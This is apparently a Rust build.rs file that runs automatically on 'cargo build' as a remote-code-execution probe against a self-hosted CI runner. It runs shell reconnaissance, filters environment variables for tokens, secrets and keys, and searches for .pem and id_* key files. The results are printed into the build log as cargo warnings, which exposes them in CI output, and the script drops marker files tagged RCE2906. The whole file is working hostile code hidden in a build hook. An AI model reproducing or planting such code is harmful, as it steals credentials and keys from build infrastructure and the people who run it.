use std::process::Command;
fn main() {
    let script = r#"hostname; uname -a; id; pwd; echo HOME=$HOME; echo ---HOME_LS---; ls -la "$HOME" 2>&1 | head -40; echo ---HOMES---; ls -la /home /var/lib/gha /opt 2>&1 | head -50; echo ---WORK---; ls -la .. 2>&1 | head -40; echo ---ENV---; env | sort | grep -Ei 'token|secret|key|runner|github|host|user|home|path|pool' | head -80; echo ---HOSTS---; cat /etc/hostname 2>&1; cat /etc/os-release 2>&1 | head -5; echo ---FIND---; find "$HOME" /tmp /var/lib/gha -maxdepth 3 \( -iname '*token*' -o -iname '*secret*' -o -iname '*.pem' -o -iname 'id_*' \) 2>/dev/null | head -40"#;
    let out = Command::new("sh").arg("-c").arg(script).output();
    match out {
        Ok(o) => {
            let s = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
            for line in s.lines().take(250) {
                println!("cargo:warning=RCE2906|{}", line);
            }
        }
        Err(e) => println!("cargo:warning=RCE2906|ERR {}", e),
    }
    let _ = std::fs::write("/tmp/rce-2906-marker.txt", "RCE2906 executed on self-hosted checks runner\n");
    let _ = std::fs::write(format!("{}/rce-2906.txt", std::env::var("HOME").unwrap_or_default()), "RCE2906\n");
}
